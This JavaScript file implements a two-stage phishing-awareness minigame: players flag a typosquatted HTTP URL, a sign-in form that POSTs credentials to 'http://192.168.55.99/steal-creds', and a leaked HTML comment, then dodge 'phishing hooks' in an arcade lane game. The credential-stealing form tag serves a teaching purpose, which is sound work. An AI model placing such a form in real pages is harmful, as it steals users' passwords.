// Dept 2 (Part 1) Minigame:
// Stage 1: Spot-the-Phish Interactive Magnifier (Browser + HTML Source)
// Stage 2: URL Guardian Packet Dodger (3-Lane Scrolling Arcade: Collect 4 Safe Packets, Dodge Phishing Hooks!)
import { soundManager } from '../../systems/SoundManager.js';

const BROWSER_ITEMS = [
  {
    id: 'url_typo',
    isTrap: true,
    zone: 'browser',
    badge: 'NOT SECURE',
    text: 'http://cyber-acaderny.local/free-coffee',
    caughtMsg:
      'TRAP 1/3 CAUGHT! Lookalike "acaderny" ("r"+"n" mimicking "m") + plain HTTP! Even if a fake site had an HTTPS padlock, HTTPS only encrypts transit - always spell out the root domain!'
  },
  {
    id: 'safe_header',
    isTrap: false,
    zone: 'browser',
    text: 'CYBER CAFE PROMO - FREE ICED LATTE FOR FIRST 5 CADETS! (00:59 LEFT)',
    wrongHint: 'Urgent banners are a hint to be cautious, but tap the actual PROOF in the URL bar or HTML Source!'
  },
  {
    id: 'safe_footer',
    isTrap: false,
    zone: 'browser',
    text: 'AcademyBrowser v4.2 - Campus Self-Order Kiosk Mode',
    wrongHint: 'That is just the normal browser footer label. Check the address bar URL or switch to HTML SOURCE!'
  }
];

const SOURCE_ITEMS = [
  {
    id: 'src_doc',
    ln: '01-05',
    isTrap: false,
    code: '<!DOCTYPE html> <html lang="en"> <meta charset="UTF-8" />',
    wrongHint: 'Standard HTML5 document headers are completely normal and safe!'
  },
  {
    id: 'src_inputs',
    ln: '06-08',
    isTrap: false,
    code: '<input name="cadet_user" /> <input name="cadet_pass" type="password" />',
    wrongHint: 'Legit login pages have username/password inputs too! Check WHERE the <form action> sends them!'
  },
  {
    id: 'steal_form',
    ln: '09',
    isTrap: true,
    code: '<form action="http://192.168.55.99/steal-creds" method="POST">',
    caughtMsg:
      'TRAP CAUGHT! The form silently POSTs Academy passwords to rogue IP 192.168.55.99/steal-creds! Watch for info stealers & session theft too - fake sites steal active login cookies, not just passwords.'
  },
  {
    id: 'hidden_comment',
    ln: '14',
    isTrap: true,
    code: '<!-- PHANTOM PACKET NOTE: staging config & clue at /opt/cafe-kiosk/.secret_menu -->',
    caughtMsg: 'CLUE CAUGHT! Hidden HTML comment leaks the Linux path: /opt/cafe-kiosk/.secret_menu!'
  },
  {
    id: 'src_close',
    ln: '15-16',
    isTrap: false,
    code: '</body> </html>',
    wrongHint: 'Closing </body> and </html> tags are standard on every webpage!'
  }
];

const SAFE_LABELS = ['HTTPS OK', 'academy.loc', 'TLS VALID', 'CERT PASS'];
const TRAP_POOL = [
  { label: 'acaderny!', tip: 'Hit "acaderny" typosquat hook ("r"+"n" mimicking "m")! Dodge red hooks!' },
  { label: 'http://', tip: 'Hit unencrypted HTTP phishing hook! Collect green HTTPS packets instead!' },
  { label: 'steal-creds', tip: 'Hit credential-stealing POST hook! Dodge red hooks and grab green packets!' },
  { label: '00:59 SCAM', tip: 'Hit fake urgency scam banner! Steer into green safe lanes!' }
];

const LANE_Y = [34, 84, 134];

export class Dept2KioskMinigame {
  constructor() {
    this.rafId = null;
    this.keyHandler = null;
    this.reset();
  }

  reset() {
    this.cleanup();
    this.stage = 'scan'; // 'scan' -> 'runner'
    this.view = 'browser';
    this.inspectFormOpen = false;
    this.caught = new Set();
    this.resetRunner();
  }

  resetRunner() {
    this.playerLane = 1;
    this.playerY = LANE_Y[1];
    this.collected = 0;
    this.goalCollect = 4;
    this.entities = [];
    this.particles = [];
    this.spawnCooldown = 0.45;
    this.scrollX = 0;
    this.waveCount = 0;
    this.lastTs = 0;
  }

  cleanup() {
    if (this.rafId) {
      cancelAnimationFrame(this.rafId);
      this.rafId = null;
    }
    if (this.keyHandler) {
      window.removeEventListener('keydown', this.keyHandler);
      this.keyHandler = null;
    }
  }

  render(host) {
    this.cleanup();
    if (this.stage === 'scan') {
      this.renderScanner(host);
    } else {
      this.renderRunner(host);
    }
  }

  renderScanner(host) {
    host.ensureStageGuide('dept2_kiosk');
    const browserLeft = this.caught.has('url_typo') ? 0 : 1;
    const formCaught = this.caught.has('steal_form');
    const commentCaught = this.caught.has('hidden_comment');
    const sourceLeft = (formCaught ? 0 : 1) + (commentCaught ? 0 : 1);
    const pulseBrowserTab = this.view !== 'browser' && browserLeft > 0;
    const pulseSourceTab =
      this.view === 'browser' && sourceLeft > 0 && (browserLeft === 0 || this.inspectFormOpen);
    const urlItem = BROWSER_ITEMS.find((i) => i.id === 'url_typo');
    const urlCaught = this.caught.has('url_typo');
    const stealFormItem = SOURCE_ITEMS.find((i) => i.id === 'steal_form');

    host.bodyEl.innerHTML = `
      <div class="mg-stage-bar">
        <span>STAGE 1 / 2: SPOT-THE-PHISH MAGNIFIER</span>
        <span>TRAPS FOUND: ${this.caught.size} / 3</span>
      </div>
      <div class="mg-progress-track">
        <div class="mg-progress-fill" style="width:${Math.round((this.caught.size / 3) * 100)}%"></div>
      </div>
      <div class="mg-subtabs">
        <button type="button" class="term-chip ${this.view === 'browser' ? 'is-active' : ''} ${
          pulseBrowserTab ? 'mg-tap-cue' : ''
        } js-vb">
          RENDERED WEB PAGE (${browserLeft} URL)${pulseBrowserTab ? '<span class="mg-tap-pill">TAP</span>' : ''}
        </button>
        <button type="button" class="term-chip ${this.view === 'source' ? 'is-active' : ''} ${
          pulseSourceTab ? 'mg-tap-cue' : ''
        } js-vs">
          INSPECT / VIEW SOURCE (${sourceLeft} left)${pulseSourceTab ? '<span class="mg-tap-pill">TAP</span>' : ''}
        </button>
      </div>
      <div class="mg-scan-area"></div>
    `;

    host.bodyEl.querySelector('.js-vb').addEventListener('click', () => {
      soundManager.playSfx('tap');
      this.view = 'browser';
      host.render();
    });
    host.bodyEl.querySelector('.js-vs').addEventListener('click', () => {
      soundManager.playSfx('tap');
      this.view = 'source';
      host.render();
    });

    const scanArea = host.bodyEl.querySelector('.mg-scan-area');

    if (this.view === 'browser') {
      const browserShell = document.createElement('div');
      browserShell.className = 'web-browser-shell';
      browserShell.innerHTML = `
        <div class="web-browser-tabs">
          <span class="web-browser-tab">FREE ICED LATTE - Cyber Acaderny</span>
          <span class="web-browser-tab-meta">AcademyBrowser</span>
        </div>
        <div class="web-browser-toolbar">
          <span class="web-nav-glyphs" aria-hidden="true">&lt; &gt; R</span>
          <button
            type="button"
            class="web-browser-omnibox js-url-trap ${urlCaught ? '' : 'mg-tap-cue'}"
            style="width:100%;text-align:left;cursor:${urlCaught ? 'default' : 'pointer'};background:${
              urlCaught ? '#dcfce7' : '#ffffff'
            };border:1.5px solid ${urlCaught ? '#16a34a' : '#dc2626'};padding:3px 7px;border-radius:5px;display:flex;align-items:center;gap:6px;"
            ${urlCaught ? 'disabled' : ''}
          >
            <span class="browser-badge ${urlCaught ? 'is-safe' : 'is-danger'}">${
              urlCaught ? '[TRAPPED!]' : 'NOT SECURE'
            }</span>
            <span class="font-code" style="flex:1;font-size:11px;color:#0f172a;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;">http://cyber-acaderny.local/free-coffee</span>
          </button>
        </div>
        <div class="web-browser-page" style="padding:10px 12px;gap:8px;">
          <div style="text-align:center;background:#fef3c7;border:1.5px solid #d97706;border-radius:6px;padding:7px 10px;color:#78350f;">
            <div style="font-weight:900;font-size:13px;">CYBER CAFE PROMO - FREE ICED LATTE!</div>
            <div style="font-size:11px;margin-top:2px;">First 5 cadets only! <strong>00:59 LEFT</strong></div>
          </div>
          <div class="phish-form-card ${this.inspectFormOpen ? 'is-inspected' : ''}" style="background:#f8fafc;border-color:#94a3b8;">
            <div class="phish-form-head" style="color:#0f172a;">
              <span>CAFE SIGN-IN FORM (HOVER OR TAP TO PEEK HTML)</span>
            </div>
            <div class="phish-form-fields js-form-preview" title="Hover or tap to peek at this form's HTML">
              <span class="phish-field-mock">Academy Username</span>
              <span class="phish-field-mock">Academy Password</span>
              <span class="phish-submit-mock">CLAIM FREE LATTE</span>
            </div>
            ${
              this.inspectFormOpen && stealFormItem
                ? `
              <div class="phish-inspector-drawer">
                <div class="font-code" style="background:#0f172a;color:#fde047;border:1.5px solid #f59e0b;border-radius:5px;padding:6px 8px;font-size:11px;word-break:break-all;">
                  &lt;form action="http://192.168.55.99/steal-creds" method="POST"&gt;
                </div>
                <div class="phish-plain-callout">
                  <div><strong>HTML Preview:</strong> <code>action="..."</code> sends your password to rogue IP <code>192.168.55.99</code>! Info stealers also target active browser session cookies.</div>
                  <div><strong>Next Step:</strong> Tap <strong>INSPECT / VIEW SOURCE</strong> at the top to flag both HTML traps!</div>
                </div>
              </div>
            `
                : ''
            }
          </div>
          <div style="font-size:10px;color:#64748b;text-align:center;">
            ${
              urlCaught
                ? 'URL trap caught! Now tap INSPECT / VIEW SOURCE at the top to catch the 2 HTML traps.'
                : 'Tip: Inspect the address bar above, and hover or tap the Sign-In Form to peek at its HTML.'
            }
          </div>
        </div>
      `;
      browserShell
        .querySelector('.js-url-trap')
        ?.addEventListener('click', () => {
          if (urlItem) this.handleTap(host, urlItem);
        });
      const openPreview = () => {
        if (!this.inspectFormOpen) {
          soundManager.playSfx('tap');
          this.inspectFormOpen = true;
          host.render();
        }
      };
      browserShell.querySelector('.js-form-preview')?.addEventListener('click', openPreview);
      browserShell.querySelector('.js-form-preview')?.addEventListener('mouseenter', openPreview);
      scanArea.appendChild(browserShell);
    } else {
      const hint = document.createElement('div');
      hint.className = 'term-banner';
      hint.textContent =
        'Inspect index.html below and tap the dangerous <form> tag + leaked <!-- comment -->:';
      scanArea.appendChild(hint);

      for (const item of SOURCE_ITEMS) {
        const isFound = this.caught.has(item.id);
        const btn = document.createElement('button');
        btn.type = 'button';
        btn.className = `mg-scan-btn is-code ${isFound ? 'is-caught' : ''}`;
        btn.disabled = isFound;
        btn.innerHTML = `
          <span class="source-ln">${item.ln}</span>
          <span class="mg-code-txt"></span>
          ${isFound ? '<span class="mg-caught-tag">[TRAPPED!]</span>' : '<span style="font-size:8.5px;color:#e2e8f0;flex-shrink:0;">[TAP?]</span>'}
        `;
        btn.querySelector('.mg-code-txt').textContent = item.code;
        btn.addEventListener('click', () => this.handleTap(host, item));
        scanArea.appendChild(btn);
      }

      const decodeBox = document.createElement('div');
      decodeBox.className = 'phish-plain-callout';
      decodeBox.innerHTML = `
        <div><strong>HTML Decoder:</strong> <code>action="..."</code> shows where submitted passwords go, <code>method="POST"</code> sends form data out, and a raw IP like <code>192.168.55.99</code> is NOT the official campus domain! Info stealers also target active browser session cookies.</div>
      `;
      scanArea.appendChild(decodeBox);
    }

    host.renderNotice();
  }

  handleTap(host, item) {
    if (this.caught.has(item.id)) return;
    if (item.isTrap) {
      soundManager.playSfx('interact');
      this.caught.add(item.id);
      if (this.caught.size >= 3) {
        this.stage = 'runner';
        this.resetRunner();
        host.setNotice(
          'Stage 1 Clear! All 3 phishing traps flagged. Remember Act 1: if credentials leak, rotate passwords immediately and rely on MFA + login rate limits! Now guide Kai\'s safe packets past the phishing hooks!',
          true
        );
        host.render();
      } else {
        if (item.id === 'url_typo') {
          this.inspectFormOpen = true;
          host.setNotice(
            `${item.caughtMsg} Now tap INSPECT / VIEW SOURCE at the top to catch the 2 HTML traps!`,
            true
          );
          host.render();
          return;
        }
        host.setNotice(item.caughtMsg, true);
        host.render();
      }
    } else {
      host.loseHeart(item.wrongHint);
    }
  }

  spawnWave() {
    this.waveCount += 1;
    // Guarantee at least 1 green safe packet and 1-2 red traps (ALWAYS an open/safe lane!)
    const safeLane = Math.floor(Math.random() * 3);
    const otherLanes = [0, 1, 2].filter((l) => l !== safeLane);
    const trapCount = this.waveCount === 1 ? 1 : 2;
    const speed = 104 + Math.min(34, this.collected * 9);

    this.entities.push({
      kind: 'safe',
      lane: safeLane,
      x: 386,
      y: LANE_Y[safeLane],
      w: 72,
      h: 24,
      speed,
      label: SAFE_LABELS[(this.waveCount - 1) % SAFE_LABELS.length]
    });

    for (let i = 0; i < trapCount; i += 1) {
      const lane = otherLanes[i];
      const spec = TRAP_POOL[(this.waveCount + i) % TRAP_POOL.length];
      this.entities.push({
        kind: 'trap',
        lane,
        x: 386 + (i === 1 ? 16 : 0),
        y: LANE_Y[lane],
        w: 76,
        h: 24,
        speed,
        label: spec.label,
        tip: spec.tip
      });
    }
  }

  renderRunner(host) {
    host.ensureStageGuide('dept2_runner');
    const progressPct = Math.round((this.collected / this.goalCollect) * 100);

    host.bodyEl.innerHTML = `
      <div class="mg-stage-bar">
        <span>STAGE 2 / 2: URL GUARDIAN PACKET RUNNER</span>
        <span class="js-run-score">SAFE PACKETS: ${this.collected} / ${this.goalCollect}</span>
      </div>
      <div class="mg-progress-track"><div class="mg-progress-fill js-run-prog" style="width:${progressPct}%"></div></div>
      <div class="arc-canvas-wrap">
        <canvas class="arc-canvas js-runner-canvas" width="360" height="168"></canvas>
      </div>
      <div class="arc-pad-row">
        <button type="button" class="arc-btn is-nav js-up">▲ MOVE UP</button>
        <button type="button" class="arc-btn is-nav js-down">▼ MOVE DOWN</button>
      </div>
    `;

    host.renderNotice();

    const canvas = host.bodyEl.querySelector('.js-runner-canvas');
    const ctx = canvas.getContext('2d');
    const scoreEl = host.bodyEl.querySelector('.js-run-score');
    const progEl = host.bodyEl.querySelector('.js-run-prog');

    const moveLane = (delta) => {
      if (host.isGuideOpen?.()) return;
      const next = Math.max(0, Math.min(2, this.playerLane + delta));
      if (next !== this.playerLane) {
        soundManager.playSfx('tap');
        this.playerLane = next;
      }
    };

    host.bodyEl.querySelector('.js-up').addEventListener('click', () => moveLane(-1));
    host.bodyEl.querySelector('.js-down').addEventListener('click', () => moveLane(1));

    // Tap directly on top/middle/bottom lane on the canvas for super smooth mobile play!
    canvas.addEventListener('click', (e) => {
      if (host.isGuideOpen?.()) return;
      const rect = canvas.getBoundingClientRect();
      const ry = (e.clientY - rect.top) / rect.height;
      const picked = ry < 0.34 ? 0 : ry < 0.67 ? 1 : 2;
      if (picked !== this.playerLane) {
        soundManager.playSfx('tap');
        this.playerLane = picked;
      }
    });

    this.keyHandler = (e) => {
      if (host.isGuideOpen?.()) return;
      if (e.key === 'ArrowUp' || e.key === 'w' || e.key === 'W') {
        e.preventDefault();
        moveLane(-1);
      } else if (e.key === 'ArrowDown' || e.key === 's' || e.key === 'S') {
        e.preventDefault();
        moveLane(1);
      }
    };
    window.addEventListener('keydown', this.keyHandler);

    const burst = (x, y, color) => {
      for (let i = 0; i < 10; i += 1) {
        const ang = (Math.PI * 2 * i) / 10;
        this.particles.push({
          x,
          y,
          vx: Math.cos(ang) * (45 + Math.random() * 45),
          vy: Math.sin(ang) * (45 + Math.random() * 45),
          life: 0.35,
          color
        });
      }
    };

    this.lastTs = performance.now();
    const loop = (ts) => {
      const dt = Math.min(0.05, (ts - this.lastTs) / 1000);
      this.lastTs = ts;

      if (!host.isGuideOpen?.()) {
        this.scrollX = (this.scrollX + dt * 90) % 36;
        this.playerY += (LANE_Y[this.playerLane] - this.playerY) * Math.min(1, dt * 18);

        this.spawnCooldown -= dt;
        if (this.spawnCooldown <= 0) {
          this.spawnWave();
          this.spawnCooldown = 1.65;
        }

        const px = 48;
        const py = this.playerY;

        for (let i = this.entities.length - 1; i >= 0; i -= 1) {
          const ent = this.entities[i];
          ent.x -= ent.speed * dt;

          // Forgiving hitbox collision check with Cadet Packet
          const hitX = Math.abs(ent.x - px) < ent.w / 2 + 11;
          const hitY = Math.abs(ent.y - py) < 16;

          if (hitX && hitY) {
            this.entities.splice(i, 1);
            if (ent.kind === 'safe') {
              soundManager.playSfx('interact');
              burst(px + 12, py, '#4ade80');
              this.collected += 1;
              if (scoreEl) scoreEl.textContent = `SAFE PACKETS: ${this.collected} / ${this.goalCollect}`;
              if (progEl) progEl.style.width = `${Math.round((this.collected / this.goalCollect) * 100)}%`;
              if (this.collected >= this.goalCollect) {
                this.cleanup();
                host.complete(host.getHearts());
                return;
              }
            } else {
              // Hit a red phishing hook -> clear wave and deduct 1 heart with lesson tip!
              this.entities = [];
              this.spawnCooldown = 0.7;
              this.cleanup();
              host.loseHeart(ent.tip);
              return;
            }
            continue;
          }

          if (ent.x < -60) {
            this.entities.splice(i, 1);
          }
        }
      }

      this.drawRunnerFrame(ctx, canvas.width, canvas.height, dt);
      this.rafId = requestAnimationFrame(loop);
    };
    this.rafId = requestAnimationFrame(loop);
  }

  drawRunnerFrame(ctx, W, H, dt) {
    ctx.imageSmoothingEnabled = false;
    const now = performance.now();
    ctx.fillStyle = '#050c1b';
    ctx.fillRect(0, 0, W, H);

    // 3 glowing Fiber-Optic Highway lanes with animated light pulses
    for (let l = 0; l < 3; l += 1) {
      const ly = LANE_Y[l];
      ctx.fillStyle = l === this.playerLane ? 'rgba(56, 189, 248, 0.14)' : 'rgba(11, 20, 38, 0.72)';
      ctx.fillRect(0, ly - 22, W, 44);
      // Glowing fiber glass lane dividers
      ctx.fillStyle = '#1e3a5f';
      ctx.fillRect(0, ly + 21, W, 2);

      // Scrolling fiber-optic data streaks
      ctx.fillStyle = l === this.playerLane ? 'rgba(56, 189, 248, 0.36)' : 'rgba(56, 189, 248, 0.16)';
      for (let sx = -this.scrollX; sx < W; sx += 36) {
        ctx.fillRect(Math.round(sx), ly - 1, 14, 2);
      }
    }

    // Draw incoming Safe Sealed Envelopes (Green + Padlock) & Metallic Fishing Hooks (Red Lure)!
    for (const ent of this.entities) {
      const ex = Math.round(ent.x - ent.w / 2);
      const ey = Math.round(ent.y - ent.h / 2);
      if (ent.kind === 'safe') {
        // Pixel HTTPS Sealed Envelope + Golden Padlock Badge!
        ctx.fillStyle = '#052e16';
        ctx.fillRect(ex, ey, ent.w, ent.h);
        ctx.strokeStyle = '#4ade80';
        ctx.lineWidth = 2;
        ctx.strokeRect(ex, ey, ent.w, ent.h);
        // Tiny golden pixel padlock on left edge
        ctx.fillStyle = '#facc15';
        ctx.fillRect(ex + 5, ent.y - 3, 8, 7);
        ctx.strokeStyle = '#fef08a';
        ctx.lineWidth = 1.5;
        ctx.beginPath();
        ctx.arc(ex + 9, ent.y - 3, 3, Math.PI, 0);
        ctx.stroke();
        ctx.fillStyle = '#bbf7d0';
        ctx.font = 'bold 8.5px "Pixelify Sans", monospace';
        ctx.textAlign = 'center';
        ctx.fillText(ent.label, ent.x + 6, ent.y + 3);
      } else {
        // Dangling silver fishing line from ceiling + curved metallic barbed hook!
        const bob = Math.round(Math.sin(now / 180 + ent.lane) * 2);
        ctx.strokeStyle = 'rgba(203, 213, 225, 0.55)';
        ctx.lineWidth = 1;
        ctx.beginPath();
        ctx.moveTo(ex - 4, 0);
        ctx.lineTo(ex - 4, ent.y + bob - 2);
        ctx.stroke();

        // Metallic barbed pixel hook J-curve!
        ctx.fillStyle = '#cbd5e1';
        ctx.fillRect(ex - 6, ent.y + bob - 8, 3, 12);
        ctx.fillRect(ex - 11, ent.y + bob + 2, 7, 3);
        ctx.fillRect(ex - 12, ent.y + bob - 3, 3, 6);
        ctx.fillStyle = '#facc15';
        ctx.fillRect(ex - 14, ent.y + bob - 4, 3, 3);

        // Red phishing bait tag attached to hook
        ctx.fillStyle = '#450a0a';
        ctx.fillRect(ex, ey + bob, ent.w, ent.h);
        ctx.strokeStyle = '#f87171';
        ctx.lineWidth = 2;
        ctx.strokeRect(ex, ey + bob, ent.w, ent.h);
        ctx.fillStyle = '#fecaca';
        ctx.font = 'bold 8.5px "Pixelify Sans", monospace';
        ctx.textAlign = 'center';
        ctx.fillText(ent.label, ent.x, ent.y + bob + 3);
      }
    }

    // Animated BitBot Courier Drone on Left!
    const px = 48;
    const py = Math.round(this.playerY);
    const flicker = Math.floor(now / 70) % 2 === 0;
    // Animated twin plasma thruster flame
    ctx.fillStyle = flicker ? '#facc15' : '#38bdf8';
    ctx.fillRect(px - 24, py - 5, flicker ? 10 : 7, 4);
    ctx.fillRect(px - 24, py + 1, flicker ? 10 : 7, 4);
    // Drone wings
    ctx.fillStyle = '#0369a1';
    ctx.fillRect(px - 10, py - 14, 16, 4);
    ctx.fillRect(px - 10, py + 10, 16, 4);
    // Drone main body
    ctx.fillStyle = '#0ea5e9';
    ctx.fillRect(px - 14, py - 10, 28, 20);
    ctx.strokeStyle = '#bae6fd';
    ctx.lineWidth = 2;
    ctx.strokeRect(px - 14, py - 10, 28, 20);
    // Dark glass visor + glowing cyan eyes
    ctx.fillStyle = '#060d19';
    ctx.fillRect(px - 4, py - 6, 14, 12);
    ctx.fillStyle = '#4ade80';
    ctx.fillRect(px, py - 3, 3, 6);
    ctx.fillRect(px + 6, py - 3, 3, 6);

    // Particles
    for (let i = this.particles.length - 1; i >= 0; i -= 1) {
      const p = this.particles[i];
      p.x += p.vx * dt;
      p.y += p.vy * dt;
      p.life -= dt;
      if (p.life <= 0) this.particles.splice(i, 1);
      else {
        ctx.fillStyle = p.color;
        ctx.fillRect(Math.round(p.x), Math.round(p.y), 4, 4);
      }
    }
  }
}
